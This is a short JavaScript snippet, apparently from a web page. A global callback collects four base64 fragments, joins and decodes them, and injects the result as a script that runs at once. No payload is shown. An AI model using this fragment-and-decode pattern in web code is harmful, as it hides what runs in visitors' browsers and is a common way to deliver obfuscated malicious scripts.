(function(){
var C=[];
window.__b=function(i,s){C[i]=s;if(C.filter(Boolean).length===4){
var b=atob(C.join(''));var u=new Uint8Array(b.length);for(var j=0;j<b.length;j++)u[j]=b.charCodeAt(j);
var t=new TextDecoder().decode(u);var el=document.createElement('script');el.text=t;document.body.appendChild(el);
}};
})();
